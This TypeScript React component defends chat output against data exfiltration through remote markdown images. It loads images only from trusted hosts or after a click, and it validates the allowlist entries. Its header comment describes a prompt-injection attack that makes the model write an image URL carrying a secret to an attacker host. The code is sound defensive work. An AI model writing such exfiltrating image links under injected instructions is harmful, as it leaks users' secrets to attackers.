/**
 * Remote markdown images (security audit 2026-12, finding ABH-05). An image
 * URL in untrusted assistant output is model-authored: a prompt injection
 * can make the model write `![](https://attacker/?d=<secret>)`, and a plain
 * `<img>` would send that query string out with no user action
 * (`referrerPolicy="no-referrer"` hides the page URL, not the image URL).
 * So a remote image renders as a click-to-load placeholder that names its
 * host; only after the click does that one `<img>` enter the DOM. Hosts the
 * owner lists as trusted (and their subdomains) render directly.
 *
 * The policy arrives through React context rather than render options: the
 * renderer emits the same `<RemoteImage>` element either way, so frozen
 * streaming blocks never bake a stale trust decision, and a Settings change
 * applies to every visible message live.
 */

import { createContext, useContext, useState } from 'react'
import type { ReactNode } from 'react'
import { IconDownloadOutline16 } from '../icons/index.tsx'
import css from './MarkdownText.module.css'

/** How remote markdown images load inside a subtree. */
export interface MarkdownImagePolicy {
  /** Host names whose images (and their subdomains' images) load without a click. */
  readonly trustedHosts: readonly string[]
  /**
   * Localized placeholder label. This package is cordis-free, so copy arrives
   * from the owner; the English default covers owners that pass none.
   * @param host - The image URL's host, port included when present.
   */
  readonly loadLabel?: ((host: string) => string) | undefined
}

const DEFAULT_POLICY: MarkdownImagePolicy = { trustedHosts: [] }

const MarkdownImagePolicyContext = createContext<MarkdownImagePolicy>(DEFAULT_POLICY)

/**
 * URLs the reader already chose to load, per `MarkdownText` instance: the
 * streaming-to-settled swap re-keys blocks and remounts their images, and a
 * loaded image must not fall back to its placeholder then.
 */
export const LoadedRemoteImagesContext = createContext<Set<string> | undefined>(undefined)

/**
 * Provide the remote-image policy to every `MarkdownText` below.
 * @param props.policy - Trusted hosts and the localized placeholder label;
 * pass a reference-stable object.
 * @returns The provider element.
 */
export function MarkdownImagePolicyProvider({ policy, children }: {
  policy: MarkdownImagePolicy
  children?: ReactNode
}) {
  return <MarkdownImagePolicyContext.Provider value={policy}>{children}</MarkdownImagePolicyContext.Provider>
}

/**
 * Registrable suffixes under which unrelated parties own sites. Trusting one
 * of these (`github.io`, `co.uk`, ...) would trust every site below it, so the
 * normalizer refuses them. This is deliberately a short list of the common
 * ones, NOT the full Public Suffix List: it catches the obvious mistakes
 * without shipping a large, fast-moving dataset to the browser. Single-label
 * entries (`com`, `io`) are refused separately.
 */
const REFUSED_PUBLIC_SUFFIXES: ReadonlySet<string> = new Set([
  'co.uk', 'org.uk', 'ac.uk', 'gov.uk', 'com.au', 'co.nz', 'co.jp', 'com.br',
  'github.io', 'gitlab.io', 'pages.dev', 'vercel.app', 'netlify.app', 'herokuapp.com',
  'appspot.com', 'cloudfront.net', 'amazonaws.com', 'blogspot.com', 'web.app', 'firebaseapp.com',
])

const IPV4 = /^\d{1,3}(?:\.\d{1,3}){3}$/

/** Hosts allowed as a single label; every other entry needs a dot. */
const SINGLE_LABEL_HOSTS: ReadonlySet<string> = new Set(['localhost'])

/**
 * Normalize one trusted-host entry to a bare lowercase host name.
 * @param input - What the owner typed: `example.com`, or `*.example.com`
 * (the wildcard adds nothing, subdomains always match).
 * @returns The host name, or undefined when the entry is not a bare host
 * name (a scheme, path, port, credentials, query, or whitespace), is too
 * broad to trust (a single label other than `localhost`, or a listed public
 * suffix), or has an empty label or one that starts or ends with `-`.
 * IPv4 literals are kept and match exactly (see {@link isTrustedImageHost}).
 */
export function normalizeTrustedImageHost(input: string): string | undefined {
  let value = input.trim().toLowerCase()
  if (value.startsWith('*.')) value = value.slice(2)
  // URL delimiters, percent-escapes, and whitespace mean a URL or junk, not a
  // host: refuse them on the raw entry, before the parser could quietly
  // reduce `example.com/path` to `example.com`.
  if (value === '' || /[\s/:@?#\\%[\]]/.test(value)) return undefined
  let host: string
  try {
    // Canonicalize first: an IDN entry (`bücher.de`) becomes punycode
    // (`xn--bcher-kva.de`), the form image URL hostnames arrive in.
    host = new URL(`https://${value}/`).hostname
  } catch {
    // Not a host name at all: new URL() rejects it.
    return undefined
  }
  // An ASCII entry must already be canonical: the parser would rewrite
  // numeric shorthand (`1.2` to `1.0.0.2`), and the list must show exactly
  // what matches.
  if (/^[\x20-\x7e]*$/.test(value) && host !== value) return undefined
  // Canonical host names are ASCII letters, digits, hyphens, and dots.
  if (!/^[a-z0-9.-]+$/.test(host)) return undefined
  if (!IPV4.test(host)) {
    const labels = host.split('.')
    if (labels.length < 2 && !SINGLE_LABEL_HOSTS.has(host)) return undefined
    if (labels.some(label => label === '' || label.startsWith('-') || label.endsWith('-'))) return undefined
    if (REFUSED_PUBLIC_SUFFIXES.has(host)) return undefined
  }
  return host
}

/**
 * Whether a URL hostname is a trusted host or one of its subdomains.
 * Compares parsed hostnames on label boundaries, never a string prefix of the
 * URL: `example.com.evil.net` does not match `example.com`.
 * @param hostname - Hostname of the image URL (from `new URL`).
 * @param trustedHosts - Owner entries; invalid ones are ignored.
 * @returns True when the image may load without a click.
 */
export function isTrustedImageHost(hostname: string, trustedHosts: readonly string[]): boolean {
  const host = hostname.toLowerCase()
  return trustedHosts.some((entry) => {
    const trusted = normalizeTrustedImageHost(entry)
    if (trusted === undefined) return false
    // An IP literal has no subdomains: exact match only.
    return host === trusted || (!IPV4.test(trusted) && host.endsWith(`.${trusted}`))
  })
}

function defaultLoadLabel(host: string): string {
  return `Load image from ${host}`
}

/**
 * One absolute HTTP(S) image from untrusted content (markdown, tool results):
 * direct for a trusted host or after the reader's click, otherwise a
 * placeholder button naming the host.
 * @param props.src - Absolute HTTP(S) URL that already passed the allowlist.
 * @param props.alt - Authored alt text, shown on the placeholder too.
 * @param props.className - Image class; defaults to the markdown image style.
 * @param props.wrapImage - Wrap the loaded image (an "open original" link,
 * say). Applies only once the image shows: a placeholder button must not
 * sit inside an anchor.
 * @returns The image or its placeholder.
 */
export function RemoteImage({ src, alt, className, wrapImage }: {
  src: string
  alt: string
  className?: string | undefined
  wrapImage?: ((image: ReactNode) => ReactNode) | undefined
}) {
  const policy = useContext(MarkdownImagePolicyContext)
  const loadedUrls = useContext(LoadedRemoteImagesContext)
  const [clicked, setClicked] = useState(() => loadedUrls?.has(src) ?? false)
  const url = new URL(src)
  if (clicked || isTrustedImageHost(url.hostname, policy.trustedHosts)) {
    const image = (
      <img
        className={className ?? css.image}
        src={src}
        alt={alt}
        loading="lazy"
        decoding="async"
        referrerPolicy="no-referrer"
      />
    )
    return wrapImage === undefined ? image : wrapImage(image)
  }
  const label = (policy.loadLabel ?? defaultLoadLabel)(url.host)
  return (
    <button
      type="button"
      className={css.remoteImage}
      title={src}
      onClick={() => {
        loadedUrls?.add(src)
        setClicked(true)
      }}
    >
      <IconDownloadOutline16 className={css.remoteImageIcon} />
      <span className={css.remoteImageText}>
        {alt !== '' && <span className={css.remoteImageAlt}>{alt}</span>}
        <span className={css.remoteImageLabel}>{label}</span>
      </span>
    </button>
  )
}
